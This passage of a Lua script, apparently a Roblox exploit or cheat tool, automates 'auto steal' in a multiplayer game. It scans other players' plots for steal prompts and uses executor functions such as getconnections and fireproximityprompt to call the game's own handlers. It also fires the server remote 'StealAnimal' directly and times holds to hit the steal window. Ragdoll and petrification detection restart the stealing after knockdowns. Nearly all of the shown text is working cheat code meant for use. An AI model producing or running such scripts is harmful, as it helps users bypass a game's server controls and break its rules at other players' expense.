					else
						pcall(function() prompt:InputHoldBegin(); prompt:InputHoldEnd() end)
					end
				end
				V3New.progress = 1
				v1Progress = 1
				task.wait(0.12)
			end)
			data.ready = true
			if generation == autoStealGeneration then
				lbIsStealing = false
				lbStealStartedAt = 0
				V3New.busy = false
				V3New.active = false
				V3New.isStealing = false
				V3New.currentTarget = nil
				V3New.progress = 0
				V3New.phase = "idle"
				StealState.active = false
				StealState.phase = "idle"
				v1Progress = 0
				setStealState(false)
			end
			if not success then
				warn("[Vest Auto Steal] " .. tostring(err))
			else
				V3New.totalSteals = (V3New.totalSteals or 0) + 1
				StealState.totalSteals = (StealState.totalSteals or 0) + 1
			end
		end)
		return true
	end
	local function exotic02ExecuteSteal(prompt)
		if V3New.busy or not prompt or not prompt.Parent then return false end
		if Player:GetAttribute("Stealing") == true then return false end
		local data = v3NewGetPromptCallbacks(prompt)
		if not data or not data.ready then return false end
		data.ready = false
		V3New.busy = true
		V3New.active = true
		V3New.isStealing = true
		V3New.currentTarget = prompt
		V3New.startTime = tick()
		V3New.progress = 0
		V3New.phase = "holding"
		V3New.generation = V3New.generation + 1
		local runGen = V3New.generation
		StealState.active = true
		StealState.startTime = V3New.startTime
		StealState.phase = "holding"
		setStealState(true)
		task.spawn(function()
			for _, callback in ipairs(data.hold) do
				if runGen ~= V3New.generation then return end
				task.spawn(callback)
			end
			local holdStart = tick()
			while tick() - holdStart < HALF_HOLD_MIN do
				if runGen ~= V3New.generation
					or not CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED
					or not prompt.Parent
					or Player:GetAttribute("Stealing") == true then
					break
				end
				local el = tick() - V3New.startTime
				V3New.progress = math.clamp(el / HALF_DURATION, 0, 1)
				v1Progress = V3New.progress
				StealState.label = math.floor(V3New.progress * 100) .. "%"
				task.wait()
			end
			local inRange = exotic02PromptDist(prompt) <= HALF_FIRE_RANGE
			local fired = false
			while true do
				if runGen ~= V3New.generation then break end
				if not CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED or not prompt.Parent then break end
				if Player:GetAttribute("Stealing") == true then break end
				local el = tick() - V3New.startTime
				if el > HALF_HOLD_MAX then break end
				V3New.progress = math.clamp(el / HALF_DURATION, 0, 1)
				v1Progress = V3New.progress
				StealState.label = math.floor(V3New.progress * 100) .. "%"
				if exotic02PromptDist(prompt) <= HALF_FIRE_RANGE then
					if not inRange then
						task.wait(HALF_ENTRY_DELAY)
					end
					if runGen == V3New.generation
						and CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED
						and prompt.Parent
						and Player:GetAttribute("Stealing") ~= true then
						V3New.phase = "triggering"
						StealState.phase = "triggering"
						fired = v3NewTriggerPrompt(prompt, data)
					end
					break
				end
				task.wait()
			end
			if runGen ~= V3New.generation then return end
			V3New.active = false
			V3New.isStealing = false
			V3New.busy = false
			V3New.currentTarget = nil
			V3New.progress = 0
			data.ready = true
			StealState.active = false
			StealState.lastResultTime = tick()
			setStealState(false)
			if fired then
				V3New.totalSteals = V3New.totalSteals + 1
				V3New.lastResult = "Stole"
				V3New.phase = "success"
				StealState.totalSteals = StealState.totalSteals + 1
				StealState.lastResult = "Stole"
			else
				V3New.failedSteals = V3New.failedSteals + 1
				V3New.lastResult = "Missed window"
				V3New.phase = "failed"
				StealState.failedSteals = StealState.failedSteals + 1
				StealState.lastResult = "Missed window"
			end
			StealState.phase = V3New.phase
			StealState.lastResultTime = tick()
			task.wait(0.05)
			if runGen == V3New.generation then
				V3New.phase = "idle"
				v1Progress = 0
				StealState.label = ""
			end
		end)
		return true
	end
	local function _startStealHeartbeat()
	if stealConnection then return end
	local elapsed = 0
	stealConnection = RunService.Heartbeat:Connect((function(dt)
	elapsed = elapsed + (dt or 0)
	local scanInterval = 0.15
	if elapsed < scanInterval then return end
	elapsed = 0
	if not CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED then return end
	if Player:GetAttribute("Stealing") == true then return end
	if _G.__ExoticAutoGrabRagdollBlocked == true then return end
	if StealState.active or V2.busy or V3New.busy then return end
	if autoStealMode == "v2" then
		return
	end
	if autoStealMode == "v1" then
		return
	end
	if autoStealMode == "v3" then
		return
	end
	if autoStealMode == "v02" then
		local prompt = v3NewFindNearestPrompt(autoStealValues.Radius)
		if prompt then exotic02ExecuteSteal(prompt) end
		return
	end
	end))
	end
	_G.ExoticAutoStealRunCycle = function(prompt, target)
	local podName = target and (target.Name or target.name) or nil
	return v1DonorExecuteSteal(prompt, podName)
	end
	local function stopStealDetection()
	if _stealDetectConns then for _, c in ipairs(_stealDetectConns) do pcall(function() c:Disconnect() end) end end
	_stealDetectConns = {}
	if _stealDetectTimer then task.cancel(_stealDetectTimer); _stealDetectTimer = nil end
	end
	local startStealDetection = (function(char)
	stopStealDetection()
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	if not hum then return end
	table.insert(_stealDetectConns, hum:GetPropertyChangedSignal("WalkSpeed"):Connect(function()
	setStealState(hum.WalkSpeed < 22)
	end))
	local function watchPrompt(obj)
	if not obj:IsA("ProximityPrompt") then return end
	table.insert(_stealDetectConns, obj.PromptButtonHoldBegan:Connect(function(player)
	if player ~= LP then return end
	setStealState(true)
	if _stealDetectTimer then task.cancel(_stealDetectTimer) end
	_stealDetectTimer = task.delay(CONFIG_AUTO_STEAL.HOLD_MAX + 0.5, function()
	setStealState(false)
	end)
	end))
	table.insert(_stealDetectConns, obj.Triggered:Connect(function(player)
	if player ~= LP then return end
	task.delay(0.2, function() setStealState(false) end)
	end))
	end
	table.insert(_stealDetectConns, workspace.DescendantAdded:Connect(function(obj)
	task.defer(watchPrompt, obj)
	end))
	_G.__ExoticWalkDescendantsBatched(plots, watchPrompt, function()
	return char.Parent ~= nil
	end)
	end)
	local function ensureSyncLoop()
	if syncLoopStarted then return end
	syncLoopStarted = true
	task.spawn(function()
	if startAutoStealSync() then
	if CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED then scanAllPlots() end
	while exoticRuntimeState.alive do
	task.wait(5)
	if not exoticRuntimeState.alive then break end
	if CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED then scanAllPlots() end
	end
	end
	end)
	end
	ensureSyncLoop()
	if Player.Character then task.defer(startStealDetection, Player.Character) end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(char)
	task.wait(0.5)
	startStealDetection(char)
	if toggleStates["auto steal"] then
	CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED = false
	if stealConnection then stealConnection:Disconnect(); stealConnection = nil end
	CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED = true
	scanAllPlots()
	_startStealHeartbeat()
	end
	end))
	_G.ExoticAutoGrab = {
		GetMode = function() return autoStealMode == "v2" and "2" or "1" end,
		SetMode = function(mode)
			local m = string.lower(tostring(mode or "v1"))
			autoStealMode = (m == "2" or m == "v2") and "v2" or "v1"
			_G.__ExoticAutoStealMode = autoStealMode
			pcall(saveConfig)
			return true
		end,
	}
	local singleStealData = {}
	local singleStealBusy = false
	local singleStealConn = nil
	local SINGLE_STEAL_RADIUS = 55   -- Aspire StealRadius
	local SINGLE_HOLD_MIN = 1.3      -- Aspire HalfHoldMin
	local SINGLE_HOLD_MAX = 2.6      -- Aspire HalfHoldMax
	local SINGLE_FIRE_RANGE = 10     -- Aspire HalfFireRange
	local SINGLE_ENTRY_DELAY = 0.1   -- Aspire HalfEntryDelay
	local function singleIsMyPlot(plotName)
		local plotsRoot = workspace:FindFirstChild("Plots")
		if not plotsRoot then return false end
		local plot = plotsRoot:FindFirstChild(plotName)
		if not plot then return false end
		local sign = plot:FindFirstChild("PlotSign")
		if sign then
			local yourBase = sign:FindFirstChild("YourBase")
			if yourBase and yourBase:IsA("BillboardGui") then
				return yourBase.Enabled == true
			end
		end
		return false
	end
	local function singleRootPart()
		local char = Player.Character
		if not char then return nil end
		return char:FindFirstChild("HumanoidRootPart")
			or char:FindFirstChild("UpperTorso")
			or char:FindFirstChild("Torso")
	end
	local function singleFindNearestPrompt(searchRadius)
		local root = singleRootPart()
		if not root then return nil end
		local plotsRoot = workspace:FindFirstChild("Plots")
		if not plotsRoot then return nil end

		-- Respect an explicit mode radius; otherwise use the Auto Steal slider.
		local radius = tonumber(searchRadius) or tonumber(autoStealValues.Radius) or SINGLE_STEAL_RADIUS
		local nearest, nearestDist = nil, math.huge

		local function isStealPrompt(prompt)
			if not prompt or not prompt:IsA("ProximityPrompt") then return false end
			local action = tostring(prompt.ActionText or ""):lower()
			local object = tostring(prompt.ObjectText or ""):lower()
			local promptName = tostring(prompt.Name or ""):lower()
			return action:find("steal", 1, true) ~= nil
				or object:find("steal", 1, true) ~= nil
				or promptName:find("steal", 1, true) ~= nil
		end

		local function promptWorldPosition(prompt, fallback)
			local parent = prompt and prompt.Parent
			if parent and parent:IsA("Attachment") then
				return parent.WorldPosition
			elseif parent and parent:IsA("BasePart") then
				return parent.Position
			end
			return fallback and fallback.Position or nil
		end

		for _, plot in ipairs(plotsRoot:GetChildren()) do
			if plot:IsA("Model") and not singleIsMyPlot(plot.Name) then
				local pods = plot:FindFirstChild("AnimalPodiums")
				if pods then
					for _, pod in ipairs(pods:GetChildren()) do
						local base = pod:FindFirstChild("Base")
						local spawn = base and base:FindFirstChild("Spawn")
						local candidates = {}
						-- Search the whole podium so prompt re-parenting in game updates
						-- does not make the scanner silently miss the steal interaction.
						for _, obj in ipairs(pod:GetDescendants()) do
							if obj:IsA("ProximityPrompt") then
								table.insert(candidates, obj)
							end
						end

						for _, prompt in ipairs(candidates) do
							if isStealPrompt(prompt) and prompt.Enabled then
								local position = promptWorldPosition(prompt, spawn)
								if position then
									local distance = (position - root.Position).Magnitude
									if distance <= radius and distance < nearestDist then
										nearest, nearestDist = prompt, distance
									end
								end
							end
						end
					end
				end
			end
		end
		return nearest
	end
	local function singlePromptDistance(prompt)
		local root = singleRootPart()
		if not root or not prompt then return math.huge end
		local part = prompt.Parent
		if part and part:IsA("Attachment") then part = part.Parent end
		if part and part:IsA("BasePart") then
			return (part.Position - root.Position).Magnitude
		end
		local ok, worldPos = pcall(function()
			return prompt.Parent and prompt.Parent.WorldPosition
		end)
		if ok and worldPos then return (worldPos - root.Position).Magnitude end
		return math.huge
	end
		-- Sunburn V2: hold to 0.96s, pause at 80%, approach to 9 studs,
		-- then complete the second fill phase before triggering.
		local V2_STEAL_RADIUS = 61
		local V2_TRIGGER_RADIUS = 14
		local V2_SET_DELAY_RADIUS = 9
		local V2_STOP_TIME = 0.96
		local V2_DURATION = 1.3
		local v2StealBusy = false
		local v2StealData = {}
		local function v2PodName(prompt)
			local node = prompt
			for _ = 1, 8 do
				if not node then break end
				if node.Name == "AnimalPodiums" then return nil end
				local parent = node.Parent
				if parent and parent.Parent and parent.Parent.Name == "AnimalPodiums" then return parent.Name end
				node = parent
			end
			return nil
		end
		local function v2ExecuteSteal(prompt)
			if v2StealBusy or not prompt or not prompt.Parent then return end
			local data = v2StealData[prompt]
			if not data then
				data = {hold = {}, trigger = {}, ready = true}
				v2StealData[prompt] = data
				pcall(function()
					if type(getconnections) ~= "function" then return end
					for _, c in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do
						if c.Function then table.insert(data.hold, c.Function) end
					end
					for _, c in ipairs(getconnections(prompt.Triggered)) do
						if c.Function then table.insert(data.trigger, c.Function) end
					end
				end)
			end
			if not data.ready then return end
			data.ready = false
			v2StealBusy = true
			local generation = autoStealGeneration
			local startedAt = tick()
			local fired = false
			StealState.active, StealState.startTime = true, startedAt
			StealState.phase, StealState.label = "holding", "0%"
			V3New.busy, V3New.active, V3New.isStealing = true, true, true
			V3New.currentTarget, V3New.startTime, V3New.progress, V3New.phase = prompt, startedAt, 0, "holding"
			setStealState(true)
			local function running()
				return generation == autoStealGeneration and CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED and autoStealMode == "v2"
			end
			local function publish(p)
				p = math.clamp(p, 0, 1)
				v1Progress, V3New.progress = p, p
				StealState.label = math.floor(p * 100 + 0.5) .. "%"
			end
			task.spawn(function()
				local ok, err = pcall(function()
					for _, fn in ipairs(data.hold) do task.spawn(function() pcall(fn) end) end
					while tick() - startedAt < V2_STOP_TIME do
						if not running() or not prompt.Parent or singlePromptDistance(prompt) > V2_STEAL_RADIUS then return end
						publish((tick() - startedAt) / V2_DURATION)
						task.wait()
					end
					publish(0.80)
					V3New.phase, StealState.phase = "approach", "approach"
					local phase2Start = tick()
					local phase2Timeout = math.max(2.99 - V2_STOP_TIME - math.max(V2_DURATION - V2_STOP_TIME, 0), 0.05)
					while running() do
						if not prompt.Parent or singlePromptDistance(prompt) > V2_STEAL_RADIUS then return end
						if singlePromptDistance(prompt) <= V2_SET_DELAY_RADIUS then break end
						if tick() - phase2Start >= phase2Timeout then return end
						task.wait()
					end
					if not running() then return end
					V3New.phase, StealState.phase = "triggering", "triggering"
					local fillStart = tick()
					local fillDuration = math.max(V2_DURATION - V2_STOP_TIME, 0.05)
					while running() do
						local fp = math.clamp((tick() - fillStart) / fillDuration, 0, 1)
						publish(0.80 + fp * 0.20)
						if fp >= 1 then
							for _, fn in ipairs(data.trigger) do task.spawn(function() pcall(fn) end) end
							if #data.trigger == 0 and type(fireproximityprompt) == "function" then pcall(fireproximityprompt, prompt) end
							local remote = ReplicatedStorage:FindFirstChild("StealAnimal")
							local podName = v2PodName(prompt)
							if remote and podName then pcall(function() remote:FireServer(podName) end) end
							fired = true
							break
						end
						task.wait()
					end
				end)
				data.ready = true
				if generation == autoStealGeneration then
					v2StealBusy = false
					StealState.active, V3New.busy, V3New.active, V3New.isStealing = false, false, false, false
					V3New.currentTarget, V3New.progress, v1Progress = nil, 0, 0
					setStealState(false)
					StealState.lastResult = fired and "Stole" or "Missed window"
					StealState.phase, V3New.phase, StealState.label = "idle", "idle", ""
					if fired then StealState.totalSteals = StealState.totalSteals + 1 else StealState.failedSteals = StealState.failedSteals + 1 end
					StealState.lastResultTime = tick()
				end
				if not ok then warn("[VEST Auto Grab V2] " .. tostring(err)) end
			end)
		end
	local function singleExecuteSteal(prompt)
		if singleStealBusy or not prompt or not prompt.Parent then return end
		local data = singleStealData[prompt]
		if not data then
			data = {hold = {}, trigger = {}, ready = true}
			singleStealData[prompt] = data
			pcall(function()
				if type(getconnections) ~= "function" then return end
				for _, c in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do
					if c.Function then table.insert(data.hold, c.Function) end
				end
				for _, c in ipairs(getconnections(prompt.Triggered)) do
					if c.Function then table.insert(data.trigger, c.Function) end
				end
			end)
		end
		if not data.ready then return end
		local generation = autoStealGeneration
		data.ready = false
		singleStealBusy = true
		local startedAt = tick()
		StealState.active = true
		StealState.startTime = startedAt
		StealState.phase = "holding"
		StealState.label = "0%"
		V3New.busy = true
		V3New.active = true
		V3New.isStealing = true
		V3New.currentTarget = prompt
		V3New.startTime = startedAt
		V3New.progress = 0
		V3New.phase = "holding"
		setStealState(true)
		local function stillRunning()
			return generation == autoStealGeneration and CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED
		end
		local function publishProgress()
			local p = math.clamp((tick() - startedAt) / SINGLE_HOLD_MAX, 0, 1)
			V3New.progress = p
			v1Progress = p
			StealState.label = math.floor(p * 100 + 0.5) .. "%"
		end
		task.spawn(function()
			local fired = false
			local ok, err = pcall(function()
				for _, fn in ipairs(data.hold) do task.spawn(function() pcall(fn) end) end
				while tick() - startedAt < SINGLE_HOLD_MIN do
					if not stillRunning() then return end
					publishProgress()
					task.wait()
				end
				local inRange = singlePromptDistance(prompt) <= SINGLE_FIRE_RANGE
				V3New.phase = "approach"
				StealState.phase = "approach"
				while true do
					if not stillRunning() then return end
					local elapsed = tick() - startedAt
					if elapsed > SINGLE_HOLD_MAX or not prompt.Parent then break end
					publishProgress()
					if singlePromptDistance(prompt) <= SINGLE_FIRE_RANGE then
						if not inRange then task.wait(SINGLE_ENTRY_DELAY) end
						V3New.phase = "triggering"
						StealState.phase = "triggering"
						for _, fn in ipairs(data.trigger) do task.spawn(function() pcall(fn) end) end
						if #data.trigger == 0 then -- fallback when getconnections is unavailable
							if type(fireproximityprompt) == "function" then
								pcall(fireproximityprompt, prompt)
							else
								pcall(function() prompt:InputHoldBegin(); prompt:InputHoldEnd() end)
							end
						end
						fired = true
						break
					end
					task.wait()
				end
				task.wait(0.05)
			end)
			data.ready = true
			if generation == autoStealGeneration then
				singleStealBusy = false
				StealState.active = false
				setStealState(false)
				V3New.busy = false
				V3New.active = false
				V3New.isStealing = false
				V3New.currentTarget = nil
				V3New.progress = 0
				v1Progress = 0
				if fired then
					StealState.totalSteals = StealState.totalSteals + 1
					StealState.lastResult = "Stole"
					StealState.phase = "success"
					V3New.phase = "success"
				else
					StealState.failedSteals = StealState.failedSteals + 1
					StealState.lastResult = "Missed window"
					StealState.phase = "failed"
					V3New.phase = "failed"
				end
				StealState.lastResultTime = tick()
				StealState.label = ""
				V3New.phase = "idle"
				StealState.phase = "idle"
			end
			if not ok then warn("[VEST Auto Grab] " .. tostring(err)) end
		end)
	end
	_G.ExoticAutoStealRunCycle = function(prompt)
		return singleExecuteSteal(prompt)
	end
	local function enableAutoSteal()
		if _G.__KyzV3AutoStealStop then pcall(_G.__KyzV3AutoStealStop) end
		if _G.__ExoticV1AutoStealStop then pcall(_G.__ExoticV1AutoStealStop) end
		if _G.__ExoticV3AutoStealStop then pcall(_G.__ExoticV3AutoStealStop) end
		if _G.__ExoticV4AutoStealStop then pcall(_G.__ExoticV4AutoStealStop) end
		CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED = true
		autoStealMode = (autoStealMode == "v2") and "v2" or "v1"
		_G.__ExoticAutoStealMode = autoStealMode
		if stealConnection then stealConnection:Disconnect(); stealConnection = nil end
		if singleStealConn then return end
		singleStealConn = RunService.Heartbeat:Connect(function()
			if not CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED or singleStealBusy then return end
			if _G.__ExoticAutoGrabRagdollBlocked == true then return end
			if Player:GetAttribute("Stealing") == true then return end
			if autoStealMode == "v2" then
				local prompt = singleFindNearestPrompt(V2_TRIGGER_RADIUS)
				if prompt then v2ExecuteSteal(prompt) end
			else
				local prompt = singleFindNearestPrompt()
				if prompt then singleExecuteSteal(prompt) end
			end
		end)
	end
	local function disableAutoSteal()
		autoStealGeneration = autoStealGeneration + 1
		CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED = false
		if singleStealConn then singleStealConn:Disconnect(); singleStealConn = nil end
		if stealConnection then stealConnection:Disconnect(); stealConnection = nil end
		if _G.__KyzV3AutoStealStop then pcall(_G.__KyzV3AutoStealStop) end
		if _G.__ExoticV1AutoStealStop then pcall(_G.__ExoticV1AutoStealStop) end
		if _G.__ExoticV3AutoStealStop then pcall(_G.__ExoticV3AutoStealStop) end
		if _G.__ExoticV4AutoStealStop then pcall(_G.__ExoticV4AutoStealStop) end
		singleStealBusy = false
		singleStealData = {}
		StealState.active = false
		StealState.phase = "idle"
		StealState.label = ""
		setStealState(false)
		v1Progress = 0
		V2.busy = false
		V2.data = {}
		if V3New then
			V3New.generation = V3New.generation + 1
			V3New.busy = false
			V3New.active = false
			V3New.isStealing = false
			V3New.currentTarget = nil
			V3New.progress = 0
			V3New.phase = "idle"
			V3New.data = {}
		end
	end
	autoStealDisableInternal = disableAutoSteal
	_G.__ExoticRagdollStealStart = function(_)
		_G.__ExoticAutoGrabRagdollBlocked = false
		enableAutoSteal()
	end
	_G.__ExoticRagdollStealStop = disableAutoSteal
	_G.__ExoticTrackConn(Player.CharacterRemoving:Connect(disableAutoSteal))
	_G.__ExoticTrackStopper(disableAutoSteal)
	;(function()
	local restartSerial = 0
	local humanoidStateConnection = nil
	local platformStandConnection = nil
	local stoneSignalConnection = nil
	local ragdollLatched = false
	local ragdollResumeScheduled = false
	local stoneDetectedUntil = 0
	local RAGDOLL_DURATION = 3.0
	local RAGDOLL_REMAINING_BEFORE_GRAB = 2.0
	local STONE_MEMORY_DURATION = 5.0
	local function isRagdollState(hum, state)
	return hum.PlatformStand
	or state == Enum.HumanoidStateType.Physics
	or state == Enum.HumanoidStateType.Ragdoll
	or state == Enum.HumanoidStateType.FallingDown
	end
	local function hasPetrificationSignal(char)
	if not char then return false end
	for _, obj in ipairs(char:GetDescendants()) do
	if not obj:FindFirstAncestorOfClass("Tool") then
	local name = obj.Name:lower()
	if name:find("medusa") or name:find("petrif") or name:find("gorgon") or name:find("stone") then
	return true
	end
	for attributeName, value in pairs(obj:GetAttributes()) do
	local key = tostring(attributeName):lower()
	if value and (key:find("medusa") or key:find("petrif") or key:find("gorgon") or key:find("stone")) then
	return true
	end
	end
	end
	end
	return false
	end
	local function restartAfterRagdoll(_cameFromStone)
	restartSerial = restartSerial + 1
	local thisRestart = restartSerial
	_G.__ExoticAutoGrabRagdollBlocked = true
	ragdollResumeScheduled = true
	disableAutoSteal()
	task.delay(math.max(0, RAGDOLL_DURATION - RAGDOLL_REMAINING_BEFORE_GRAB), function()
	if thisRestart ~= restartSerial then return end
	ragdollResumeScheduled = false
	if not toggleStates["auto steal"] then return end
	_G.__ExoticAutoGrabRagdollBlocked = false
	if not CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED then enableAutoSteal() end
	end)
	end
	local function bindRagdollRestart(char)
	if humanoidStateConnection then
	humanoidStateConnection:Disconnect()
	humanoidStateConnection = nil
	end
	if platformStandConnection then
	platformStandConnection:Disconnect()
	platformStandConnection = nil
	end
	if stoneSignalConnection then
	stoneSignalConnection:Disconnect()
	stoneSignalConnection = nil
	end
	ragdollLatched = false
	stoneDetectedUntil = 0
	local hum = char and (char:FindFirstChildOfClass("Humanoid") or char:WaitForChild("Humanoid", 5))
	if not hum then return end
	if hasPetrificationSignal(char) then
	stoneDetectedUntil = tick() + STONE_MEMORY_DURATION
	end
	stoneSignalConnection = char.DescendantAdded:Connect(function(obj)
	if obj:FindFirstAncestorOfClass("Tool") then return end
	local name = obj.Name:lower()
	if name:find("medusa") or name:find("petrif") or name:find("gorgon") or name:find("stone") then
	stoneDetectedUntil = tick() + STONE_MEMORY_DURATION
	end
	end)
	local function updateRagdollState(state)
	if hasPetrificationSignal(char) then
	stoneDetectedUntil = tick() + STONE_MEMORY_DURATION
	end
	local ragdolled = isRagdollState(hum, state)
	if toggleStates["Ragdoll Steal"] == true and _G.VenomRagdollLogic then
		if ragdolled and not ragdollLatched then
			ragdollLatched = true
			if tick() <= stoneDetectedUntil and type(_G.VenomRagdollLogic.MarkMedusa) == "function" then
				pcall(_G.VenomRagdollLogic.MarkMedusa)
			end
		elseif not ragdolled then
			ragdollLatched = false
		end
		return
	end
	if ragdolled and not ragdollLatched then
	ragdollLatched = true
	restartAfterRagdoll(tick() <= stoneDetectedUntil)
	elseif not ragdolled then
	ragdollLatched = false
	if not ragdollResumeScheduled then
	_G.__ExoticAutoGrabRagdollBlocked = false
	if toggleStates["auto steal"] and not CONFIG_AUTO_STEAL.AUTO_STEAL_ENABLED then
		enableAutoSteal()
	end
	end
	end
	end
	humanoidStateConnection = hum.StateChanged:Connect(function(_, state)
	updateRagdollState(state)
	end)
	platformStandConnection = hum:GetPropertyChangedSignal("PlatformStand"):Connect(function()
	updateRagdollState(hum:GetState())
	end)
	end
	if Player.Character then task.defer(bindRagdollRestart, Player.Character) end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(char)
	restartSerial = restartSerial + 1
	ragdollResumeScheduled = false
	_G.__ExoticAutoGrabRagdollBlocked = false
	bindRagdollRestart(char)
	end))
	end)()
	FeaturePostToggle["auto steal"] = function(active)
	if active then
	if _G.__ExoticAutoGrabRagdollBlocked ~= true then enableAutoSteal() end
	else
	disableAutoSteal()
	end
	end
	if toggleStates["auto steal"] then enableAutoSteal() end
	end
	do
	do
	local function setFeatureState(featureName, state)
	if featureName == "Awoken Skin" then state = false end
	if toggleStates[featureName] == state then return end
	if state == true and featureName == "Awoken Skin" and toggleStates["Violette Custom Skins"] then
		toggleStates["Violette Custom Skins"] = false
		if FeaturePostToggle["Violette Custom Skins"] then pcall(FeaturePostToggle["Violette Custom Skins"], false) end
		if toggleVisualUpdaters["Violette Custom Skins"] then pcall(toggleVisualUpdaters["Violette Custom Skins"]) end
	elseif state == true and featureName == "Violette Custom Skins" and toggleStates["Awoken Skin"] then
		toggleStates["Awoken Skin"] = false
		if FeaturePostToggle["Awoken Skin"] then pcall(FeaturePostToggle["Awoken Skin"], false) end
		if toggleVisualUpdaters["Awoken Skin"] then pcall(toggleVisualUpdaters["Awoken Skin"]) end
	end
	toggleStates[featureName] = state
	if FeaturePostToggle[featureName] then
	FeaturePostToggle[featureName](state)
	end
	if toggleVisualUpdaters[featureName] then
	toggleVisualUpdaters[featureName]()
	end
	saveConfig()
	end
	local function disableBoth()
	setFeatureState("Autoplay", false)
	end
	local function showStealCountdown(char)
	if not char then return end
	local nowT = os.clock()
	if _G._ExoticHitCountdownLast and (nowT - _G._ExoticHitCountdownLast) < 0.15 then return end
	_G._ExoticHitCountdownLast = nowT
	local gen = (_G._ExoticHitCountdownGen or 0) + 1
	_G._ExoticHitCountdownGen = gen
	_G._ExoticHitCountdownActive = true
	if _G._ExoticHitCountdownBB then
	pcall(function() _G._ExoticHitCountdownBB:Destroy() end)
	_G._ExoticHitCountdownBB = nil
	end
	pcall(function() _G._ExoticShowStealCountdown = showStealCountdown end)
	local root = char:FindFirstChild("LowerTorso") or char:FindFirstChild("Torso") or char:FindFirstChild("UpperTorso") or char:FindFirstChild("HumanoidRootPart")
	if not root then _G._ExoticHitCountdownActive = false; return end
	local bb = Instance.new("BillboardGui")
	bb.Name = "ExoticHitCountdown"
	bb.Adornee = root
	bb.Size = UDim2.new(0, 120, 0, 56)
	bb.StudsOffset = Vector3.new(0, 0.6, 0)
	bb.AlwaysOnTop = true
	bb.LightInfluence = 0
	local parentGui = Player and (Player:FindFirstChildOfClass("PlayerGui") or game:GetService("CoreGui")) or game:GetService("CoreGui")
	bb.Parent = parentGui
	_G._ExoticHitCountdownBB = bb
	local frame = Instance.new("Frame", bb)
	frame.Size = UDim2.new(1, 0, 1, 0)
	frame.BackgroundTransparency = 1
	frame.BorderSizePixel = 0
	local label = Instance.new("TextLabel", frame)
	label.Size = UDim2.new(1, 0, 1, 0)
	label.Position = UDim2.new(0, 0, 0, 6)
	label.BackgroundTransparency = 1
	label.Text = "3"
	label.TextScaled = false
	label.TextSize = 28
	label.Font = Enum.Font.FredokaOne
	label.TextColor3 = Color3.fromRGB(175, 180, 185)
	label.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
	label.TextStrokeTransparency = 0
	label.ZIndex = 10
	label.TextTransparency = 1
	local function animateText(txt, color)
	label.Text = txt
	if color then label.TextColor3 = color end
	local hold = (txt == "STEAL!") and 1.0 or 0.76
	for i = 0, 6 do
	label.TextTransparency = 1 - (i / 6)
	task.wait(0.02)
	if _G._ExoticHitCountdownGen ~= gen then return false end
	end
	task.wait(hold)
	if _G._ExoticHitCountdownGen ~= gen then return false end
	for i = 0, 6 do
	label.TextTransparency = i / 6
	task.wait(0.02)
	if _G._ExoticHitCountdownGen ~= gen then return false end
	end
	return true
	end
	task.spawn(function()
	pcall(function()
	label.TextStrokeTransparency = 0
	label.TextColor3 = Color3.fromRGB(175, 180, 185)
	for step = 0, 24 do
	local value = 2.4 - (2.4 * step / 24)
	local display = value <= 0.05 and "0" or string.format("%.1f", value)
	label.Text = display
	label.TextTransparency = 0
	for i = 0, 2 do
	label.TextTransparency = 0.18 * i
	task.wait(0.02)
	if _G._ExoticHitCountdownGen ~= gen then return end
	end
	if _G._ExoticHitCountdownGen ~= gen then return end
	task.wait(0.08)
	if _G._ExoticHitCountdownGen ~= gen then return end
	end
	if not animateText("STEAL!", Color3.fromRGB(175, 180, 185)) then return end
	end)
	if _G._ExoticHitCountdownGen == gen then
	pcall(function() bb:Destroy() end)
	if _G._ExoticHitCountdownBB == bb then _G._ExoticHitCountdownBB = nil end
	_G._ExoticHitCountdownActive = false
	local shouldStart = (_G.__ExoticPendingAutoplayAfterCountdown == true) or (toggleStates["Autoplay"] == true)
	_G.__ExoticPendingAutoplayAfterCountdown = false
	if shouldStart and toggleStates["Autoplay"] == true then
	task.defer(function()
	if toggleStates["Autoplay"] ~= true then return end
	if Player:GetAttribute("Stealing") == true then return end
	pcall(function()
	if type(_G.__ExoticStartAutoplay) == "function" then
	_G.__ExoticStartAutoplay()
	elseif FeaturePostToggle and type(FeaturePostToggle["Autoplay"]) == "function" then
	FeaturePostToggle["Autoplay"](true)
	end
	end)
	end)
	end
	end
	end)
	end
	local function attachDamageDetection(char)
	local hum = char:FindFirstChildOfClass("Humanoid")
	if not hum then return end
	local lastHealth = hum.Health
	hum.HealthChanged:Connect(function(newHealth)
	if newHealth < lastHealth then
	disableBoth()
	pcall(function() showStealCountdown(char) end)
	end
	lastHealth = newHealth
	end)
	if hum.StateChanged then
	hum.StateChanged:Connect(function(oldState, newState)
	local isRagdolled = (newState == Enum.HumanoidStateType.Physics or newState == Enum.HumanoidStateType.Ragdoll or newState == Enum.HumanoidStateType.FallingDown)
	if isRagdolled then
	pcall(function() showStealCountdown(char) end)
	end
	end)
	end
	pcall(function()
	hum:GetPropertyChangedSignal("PlatformStand"):Connect(function()
	if hum.PlatformStand then pcall(function() showStealCountdown(char) end) end
	end)
	end)
	hum.Died:Connect(function()
	disableBoth()
	end)
	end
	if Player.Character then
	attachDamageDetection(Player.Character)
	end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(char)
	local hum = char:WaitForChild("Humanoid", 5)
	if hum then
	disableBoth()
	attachDamageDetection(char)
	else
	task.wait(0.5)
	disableBoth()
	attachDamageDetection(char)
	end
	end))
	end
	do
	local unwalkState = {
		generation = 0,
